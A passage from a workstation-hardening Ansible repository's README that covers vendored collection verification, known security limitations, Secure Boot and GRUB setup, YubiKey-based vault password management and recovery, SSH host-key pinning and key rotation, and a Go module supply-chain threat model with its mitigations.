   delay or drop a scheduled run, and stops them after 60 days without repository activity). The `Makefile` and `.github/` are not
   on the list: neither is an input to the comparison. A change to the check itself is judged by the version of the check it
   carries, so review is the control there; `test-workflow-guards.py` only catches accidental weakening. `Collection Manifest
   Verification` checks the Python manifest; `Galaxy Collections Runtime Verification` and `Collections Upstream Source
   Verification` (`scripts/verify-vendor-tarball.sh`) compare against Galaxy and upstream release tags
5. **Audit trail** — tarballs are committed to git, not ignored

### Upgrade procedure

```bash
# 1. Bump the version in requirements.yml, in INSTALL_COLLECTIONS in the Makefile, in COLLECTIONS in
#    scripts/verify-vendor-tarball.sh and in the tarball list in .github/actions/ci-setup/action.yml, then:
make vendor-collections

# 2. Review the upstream changelog for new tasks, plugins, network calls and privilege escalation
tar -xzOf collections-dist/community-general-<new>.tar.gz CHANGELOG.rst | head -100

# 3. Compare vendored runtime files against the upstream release tag (needs network and git; CI runs the same check)
scripts/verify-vendor-tarball.sh

# 4. Diff old and new plugins
d=$(mktemp -d)
mkdir "$d/old" "$d/new"
tar -xzf collections-dist/community-general-<old>.tar.gz -C "$d/old"
tar -xzf collections-dist/community-general-<new>.tar.gz -C "$d/new"
diff -r "$d/old/plugins" "$d/new/plugins" | head -50

# 5. Commit with signoff on a branch and open a PR; review the diff before merging
git add requirements.yml Makefile scripts/verify-vendor-tarball.sh .github/actions/ci-setup/action.yml \
  collections-dist
git commit -s -m "Collections: bump community.general to <new>"
```

When enforcement is enabled, re-sign `SHA256SUMS` and replace `SHA256SUMS.asc` in the same commit (the pre-commit hook rejects a
stale signature), and verify the signature before trusting the checksums:

```bash
gpg --keyserver keys.openpgp.org --recv-keys <fingerprint-from-registry>
gpg --list-key <fingerprint-from-registry>
gpg --verify collections-dist/SHA256SUMS.asc collections-dist/SHA256SUMS
```

## Known Limitations

- **Bluetooth** — `system_disable_bluetooth` defaults to `true` (CIS 2.1.5, blacklists `btusb`/`bluetooth`). Set it to `false` if you rely
  on Bluetooth peripherals.
- **ptrace_scope (CIS 1.6.3)** — `system_ptrace_scope` defaults to 1 (parent-only). Set 0 in `config.yml` on developer machines that need
  `gdb -p` or `dlv attach`.
- **claude.ai install.sh** — downloaded with `get_url` and run only when it matches `claude_install_sha256` (`claude_pinned_version` is a
  minimum version); the binaries it fetches come from Anthropic's rolling release channel and are not pinned by this repo.
- **Antigravity CLI (agy)** — the tarball is checked against the SHA-512 in the vendor's release manifest, fetched over TLS in the
  same run; nothing in this repo pins the version or hash, so integrity rests on the vendor's manifest host and storage bucket
  (the role only requires the URL to be in that bucket).
- **Codex CLI updates** — the role installs the committed pin (`roles/codex/files/package.json`, launcher and native archives checked
  by `npm ci` against the committed lock) only when Codex is missing or older; a newer copy from `npm install -g @openai/codex` (Codex's own
  update prompt) is kept and is not pinned.
- **SHA256-only release binaries** — tkn, ec, operator-sdk, sops, actionlint and zizmor use pinned SHA256 checksums without signature or
  attestation checks (tkn and ec upstreams publish no Sigstore attestations; see the TODOs in
  `roles/packages/tasks/install_standalone_binaries.yml`). This defends against CDN corruption but not a compromised release or maintainer
  account. Review upstream releases before updating hashes in `roles/packages/defaults/main.yml`. cosign upgrades verify the Sigstore
  bundle.
- **Tailscale operator and netfilter (Linux)** — `packages_tailscale_operator` (default: the login user) lets every process running as
  that user, agents included, change any Tailscale setting without sudo: exit node, Tailscale SSH, logout, and netfilter. Beside IT's
  NetBird the packages role turns Tailscale's netfilter rules off, which also drops Tailscale's 100.64.0.0/10 anti-spoofing rule; with
  `rp_filter=2` a host on the LAN could then send packets with a CGNAT source address. firewalld zones are per interface, so this
  widens little, but an operator can turn netfilter back on (breaking NetBird) or off. Set `packages_tailscale_operator: ''` to stop
  managing the operator (`sudo tailscale set --operator=` clears one already set).
- **lockdown=integrity is not userspace integrity** — it restricts kernel self-modification (unsigned modules, `/dev/mem` writes, kexec of
  unverified kernels) and does nothing about executed binaries. No IMA appraisal policy is deployed (Fedora's default is measure-only).
  Mitigations: SELinux enforcing, optional AIDE (`system_aide_enabled: true`), or a full IMA appraisal setup this playbook does not provide.
- **Swap and vault memory remanence** — Ansible decrypts the vault into process memory; under memory pressure the pages can be swapped to a
  block device and survive a reboot. `vm.swappiness: 1` minimizes swapping (override to 0 via `system_sysctl_extra_additional` on LUKS
  hosts); zram-only hosts keep pages in RAM and use `system_zram_swappiness`. Use LUKS on swap partitions, run `make all` on a local console
  and reboot promptly afterwards.
- **LUKS TRIM/discard** — `system_luks_discards_enabled: false` (default) avoids SSD wear-pattern leakage. Enable only where SSD longevity
  outweighs that risk; smoke-test warns when discard is active.
- **Vault password strength** — the vault password is the 160-bit YubiKey HMAC-SHA1 output, about 80-bit strength against Grover-style
  attacks (YubiKey firmware has no HMAC-SHA256). Accepted risk; revisit when hardware supports a stronger primitive.
- **Vault and CI** — CI copies `scripts/vault-pass-ci.sh` over `vault-pass.sh`; the committed `vault.yml` is a plaintext stub.
  Committing a vault encrypted with the real password breaks CI jobs that decrypt with the dummy password, and CI rejects a vault
  encrypted with the dummy password.

## Secure Boot + GRUB bootloader password

`lockdown=integrity` without Secure Boot is weakened by an unprotected GRUB: a physical attacker can edit the kernel command line before
lockdown activates. Both protections are needed.

- Secure Boot is a firmware setting (out of scope for Ansible: a wrong value can leave a machine unbootable, it needs a reboot and
  vendor-specific tooling). `make preflight` warns while it is off and `make smoke-test` FAILs `secure-boot`. Enable it before the first
  `sys_lockdown` run:
  1. Check state: `mokutil --sb-state`. Fedora's shim is signed by Microsoft's third-party UEFI CA; if `mokutil --db | grep Subject` shows
     no `Microsoft Corporation UEFI CA`/`Microsoft UEFI CA` entry, the firmware must allow it first or Fedora will not boot.
  2. Firmware setup (reboot, F1 on ThinkPads) > Security > Secure Boot: enable `Allow Microsoft 3rd Party UEFI CA` (if listed), then
     `Secure Boot`. Save and exit. Undo: disable Secure Boot in the same menu.
  3. ThinkPads also expose these settings to root through the `thinklmi` driver
     (`/sys/class/firmware-attributes/thinklmi/attributes/{Allow3rdPartyUEFICA,SecureBoot}`, see the kernel firmware-attributes ABI).
     That path is unverified for writes on this model, so use the firmware menu.
  4. After the reboot confirm `mokutil --sb-state` says `SecureBoot enabled` and the system booted normally, then continue.
- The GRUB superuser password is opt-in: set `system_grub_password_enabled: true` in `config.yml` and `vault_grub_password_hash` in the
  vault (generate with `grub2-mkpasswd-pbkdf2`; never put the hash in `config.yml`). Leaving the hash empty while
  `system_grub_password_enabled` is true fails provisioning at the hash assert (it does not disable the GRUB password). The default,
  `system_grub_password_enabled: false`, sets no password. RHEL CSB skips it (IT manages the bootloader).
- A GRUB password does not stop a physical attacker from entering firmware setup to change boot order or disable Secure Boot. Set a
  UEFI/BIOS admin password in firmware (not configurable via Ansible). The playbook warns when it cannot confirm one via
  `fwupdmgr get-bios-setting`.

## Vault Security

- `secrets/vault.yml` is outside inventory discovery. Play 0 loads and validates it only for selected `secret` tasks.
  `NOKEY=1` skips those tasks without a password helper; non-secret chunks run keyless automatically. Secrets still need the key.
  `make vault-edit` is unchanged.
- Vault ships as a plaintext stub (`vault_placeholder`); `make vault-init` adds the SSH keys from `make ssh-keys` and
  encrypts it with the YubiKey-derived vault password (`make vault-edit` for later changes)
- The production vault password is derived from YubiKey HMAC-SHA1 challenge-response
- `vault-pass.sh` is gitignored; `make bootstrap` creates a stub from `vault-pass-ci.sh` (integrity-checked)
- The pre-commit hook blocks committing unencrypted vault files that contain real variables
- Rotate the password or add a YubiKey: § "Lost or Compromised YubiKey" (decrypt, `make setup-yubikeys`, `make ssh-keys`,
  add each new `.pub` line to `vault_ssh_auth_key_pub`, `make vault-init`)

### Setting Up vault-pass.sh

Use the script. It programs all YubiKeys in one run, verifies each produces identical output, and writes `vault-pass.sh` atomically:

```bash
make setup-yubikeys
```

`scripts/setup-yubikeys.sh` generates a fresh HMAC secret, programs slot 2 of each key, and verifies the outputs match. The secret never
touches disk and is never displayed. Keep the YubiKeys in separate physical locations.

The helper holds no secret and is the same file on every machine. To write it without programming keys (keys already
programmed with the secret, for example on a second machine), run `scripts/write-vault-pass.sh`: it writes
`scripts/vault-pass.sh` (mode 700) and its `vault-pass.sh.sha256` baseline. On a new machine that reuses an existing
vault, `make vault-import FROM=HOST:PATH` does that, fetches the encrypted vault and checks that a key opens it. For a
first vault, follow with:

```bash
make ssh-keys && make vault-init
```

With skip-worktree set, a pull that changes the committed stub aborts ("would be overwritten"); nothing is lost. To take it:
copy `secrets/vault.yml` aside, `git update-index --no-skip-worktree secrets/vault.yml`,
`git checkout -- secrets/vault.yml`, pull, `git update-index --skip-worktree secrets/vault.yml`, then copy the
encrypted file back (in that order, so the encrypted vault is never a stageable change).

### Lost or Compromised YubiKey

Shared vault ([docs/shared-vault.md](docs/shared-vault.md)): each YubiKey is its own age recipient, so drop a lost one
with `make vault-remove-key RECIPIENT=age1...` (new password, nothing to reprogram). The rest of this section is for the
per-machine HMAC-SHA1 vault.

`make setup-yubikeys` enforces a recovery path:

1. **Hardware redundancy (recommended)** — program 2+ YubiKeys in one session with the same secret and store them separately; any one
   unlocks the vault.
2. **Password manager backup (single YubiKey)** — with one key programmed the script offers this instead of a backup key; it shows the vault
   password and refuses to continue until you answer y that it is saved in your password manager (it cannot verify that).

The HMAC secret cannot be read back from a YubiKey and the script never displays it, so a replacement key cannot be cloned afterwards.
To rotate to new keys, decrypt with a surviving key (`ansible-vault decrypt secrets/vault.yml`) or the saved password (below),
re-run `make setup-yubikeys` (which generates a new secret and so changes the vault password), update the SSH keys (below) in the
decrypted file, then re-encrypt it with `make vault-init`. (`rekey` needs an encrypted file and fails on plaintext.) Adding a backup
YubiKey later is the same procedure with every key.

**Replacing SSH keys** (new, lost or rotated YubiKey): `make ssh-keys` with the new key, then `make vault-ssh-auth-keys`
(adds each new `.pub`); for a lost key, edit the vault (`make vault-edit`, or the decrypted file directly).
`vault_ssh_auth_key_pub` holds one `.pub` line per YubiKey: add the new one and delete a lost one. Its first line must match
`vault_ssh_auth_key`: if the lost key was `id_ed25519_sk`, set `vault_ssh_auth_key` to a surviving key file (such as
`id_ed25519_sk_backup`) and move its `.pub` line first. Once the vault is encrypted (`make vault-init` after a decrypt), run
`make apply CHUNK=ssh_client`, then `make apply CHUNK=ssh_authorized_keys` at the console with a second session open.

**Recovering with the saved password:**

1. Retrieve the password and read it into the shell without recording it in history: `read -rs VAULT_PASS && export VAULT_PASS`
2. Create a temporary password script:

   ```bash
   umask 077
   tmp=$(mktemp -d)
   printf '#!/bin/bash\necho "%s"\n' "$VAULT_PASS" > "$tmp/vault-pass-temp.sh"
   chmod 700 "$tmp/vault-pass-temp.sh"
   ```

3. Call `ansible-vault` directly. Do not use `make vault-*`, because the wrapper pins `scripts/vault-pass.sh`:

   ```bash
   ansible-vault view --vault-password-file "$tmp/vault-pass-temp.sh" secrets/vault.yml
   ansible-vault decrypt --vault-password-file "$tmp/vault-pass-temp.sh" secrets/vault.yml
   ```

   After `decrypt`, program the replacement key with `make setup-yubikeys`, update the SSH keys (Replacing SSH keys above) and
   re-encrypt with `make vault-init`.

4. Shred the temporary script and unset the variable: `shred -u "$tmp/vault-pass-temp.sh"; rmdir "$tmp"; unset VAULT_PASS`

**No YubiKey and no saved password** — the vault is permanently inaccessible. Re-create the secrets, replace `secrets/vault.yml`
with the stub (`git show HEAD:secrets/vault.yml > secrets/vault.yml`), move the lost keys' `~/.ssh/id_ed25519_sk*`
files aside (`vault-init` would fill them in), then run `make setup-yubikeys`, `make ssh-keys` and `make vault-init`.

## Internal SSH Git Host Setup

For repositories on internal SSH git servers (not GitHub), pre-seed host keys with optional fingerprint pinning to prevent MITM at first
connection. Configure `ssh_work_keyscan_hosts` in `config.yml` (work profile only):

```yaml
ssh_work_keyscan_hosts:
  - {host: internal-git.example.com, fingerprint: "SHA256:..."}
```

1. Request each server's SSH host key fingerprint from its administrators over a secure out-of-band channel (phone, in person, verified
   email)
2. Confirm it: `ssh-keyscan -t ed25519 internal-git.example.com | ssh-keygen -lf /dev/stdin`
3. Add it as the `fingerprint` field. Omitting `fingerprint` means trust on first use (less secure). A placeholder that is not a full
   `SHA256:` value defers the host: nothing is seeded and its SSH repos are skipped until you set the real value

`roles/ssh/tasks/keyscan_host.yml` seeds `~/.ssh/known_hosts` (work profile only). The `git_repos` role does not seed hosts: it clones SSH
repos only from hosts already in `known_hosts` and defers the rest to `make apply CHUNK=ssh_client` then
`make apply CHUNK=repos`. GitHub keys are seeded from a pinned key. Every URL form git reaches over SSH is checked (`ssh://`,
`git+ssh://`, `ssh+git://`, scp-like `[user@]host:path`), under the name ssh will look up: `[host]:port` for a port other than 22
(from the URL or `~/.ssh/config`), or the `HostKeyAlias`. The ssh role seeds port 22 only: add a verified key for another port to
`known_hosts` as `[host]:port` yourself. An SSH URL whose host cannot be read for sure (brackets, `%` escapes) is skipped.

## SSH Key Rotation

Auth keys: move `~/.ssh/id_ed25519_sk`, its `.pub` and `id_ed25519_sk_backup*` aside, then `make ssh-keys` (FIDO2 PIN,
`-O verify-required`, one key per YubiKey). Signing key: `ssh-keygen -t ed25519-sk -O verify-required -f ~/.ssh/id_ed25519_sk_signing`.

Then:

1. Run `make vault-signing-key` for the signing key (it copies the key files in; nothing to paste), then `make vault-edit` and
   update `vault_ssh_auth_key` and `vault_ssh_auth_key_pub` (multi-line key files go in as YAML block scalars,
   `vault_ssh_auth_key: |` with every line indented; see the `vault.yml` header)
2. Run `make apply CHUNK=ssh_client`, then `make apply CHUNK=ssh_authorized_keys` (at the console, second session open);
   `authorized_keys` is written with `exclusive: true`, so the old key is removed from this machine. Then `make apply CHUNK=dotfiles`
   rewrites `~/.config/git/allowed_signers` with the new signing key.
3. Remove the old public key from `authorized_keys` on every other machine that trusted it

`ykman fido info` shows PIN state. sshd hardening accepts only ed25519 and FIDO2 (`sk-ssh-ed25519`) keys.

## Go Module Supply Chain

Go tools installed with `go install` (gofumpt, gopls, golangci-lint, govulncheck, gci, stern, controller-gen, the k8s code-generator
tools, subctl; work profile only) pull dozens of transitive dependencies each.

**Threat model.** `go install` compiles and does not run package `init()` code; injected code runs the first time the installed tool is
executed, with the user's privileges. Go's module checksum database (GOSUMDB) detects tampered module content and proxy tampering. It does
not detect a malicious release published by a compromised maintainer, GOPROXY or TLS hijack of the first fetch, typosquatting, or a
backdoored
dependency that already has a valid checksum. It covers the whole build list, not only direct modules. Built binaries are not hash-pinned:
their bytes depend on the local toolchain and flags, so no upstream binary hash exists.

**Mitigations** (`roles/packages/tasks/main.yml` and `roles/packages/tasks/install_go_tools.yml`):

1. **Version pinning** in `roles/packages/defaults/main.yml` (`packages_*_version`); bumps need deliberate review
2. **GONOSUMDB validation** (`main.yml`) — the effective `GONOSUMDB`/`GOPRIVATE` value may contain only private patterns; public hosts,
   wildcard owners, patterns covering the installed public tools and unsupported glob syntax are rejected
3. **GOSUMDB enforcement** (`install_go_tools.yml`) — Go verifies the database with the `sum.golang.org` key even when
   `packages_gosumdb` selects an HTTPS mirror. If the server is unreachable, the role warns and skips Go tool installs,
   including versioned subctl builds. CI also rejects a disabled GOSUMDB.
4. **No retry on integrity failures** — only `permission denied` and dropped connections to the module proxy (stream errors, resets,
   timeouts) are retried; checksum mismatches fail fast
5. **Sanity checks** — `scripts/smoke-test.sh` runs each installed Go tool's version command (gofumpt, gopls, stern, govulncheck, gci,
   golangci-lint, subctl; controller-gen and the code generators are not checked); this does not catch stealthy payloads
6. **Isolation** — `make container` provisions the dev tier in a distrobox, which bind-mounts `$HOME` (same UID) and is not a credential
   boundary: host `~/.ssh`, `~/.gnupg`, and `scripts/vault-pass.sh` (when the checkout is under `$HOME`) are readable inside it. Mount-level
   isolation is not configured by this repo. The host-exec allowlist (`distrobox_host_exec_commands`) keeps shells out, but host
   `podman` (allowed) can run a privileged container on the host, so it is effectively a host shell.

**Hardening options by risk:**

- Baseline: pinned versions, GOSUMDB, `govulncheck` on your own projects, periodic `make smoke-test`
- Monitoring: enable AIDE (`system_aide_enabled: true`) and audit rules for credential paths; inspect `journalctl` after installs
- Isolation: do untrusted code review and testing only inside the `make container` environment
- Strict: install pre-built release binaries with verified checksums or signatures where upstreams publish them, use an internal vetted
  proxy, or provision from an air-gapped mirror

**Configuration** (`config.yml`):

```yaml
packages_gosumdb: "sum.example.com"                          # GOSUMDB becomes "sum.golang.org https://sum.example.com"
dotfiles_gonosumdb: "*.internal.example.com"                  # private module domains only
packages_goproxy: "https://goproxy.example.com,direct"        # corporate proxy with direct fallback
```

With `packages_gotoolchain: auto`, Go also uses `packages_goproxy` for toolchain downloads.
For air-gapped environments set `packages_goproxy: 'off'` or point it at an internal proxy only.

**Corporate builds with fapolicyd** may block `go install` compilation in `/tmp`. Options: set the proxy variables above, ask your IT team
to allow `proxy.golang.org` and `sum.golang.org`, use pre-built binaries where the repo provides them (`install_binary_downloads.yml`:
kind, helm, kustomize, k9s; oc/kubectl/opm via `install_oc_opm.yml`; standalone tools via `install_standalone_binaries.yml`; none of the
Go tools listed above), or, where a dev container already exists, run the tools inside it (`distrobox enter
<container-name> -- gofumpt --version`, or `toolbox run -c <container-name> gofumpt --version` for a Toolbx one;
`make container` creates one only while fapolicyd does not enforce).

Report supply chain issues in Go itself to <security@golang.org>.
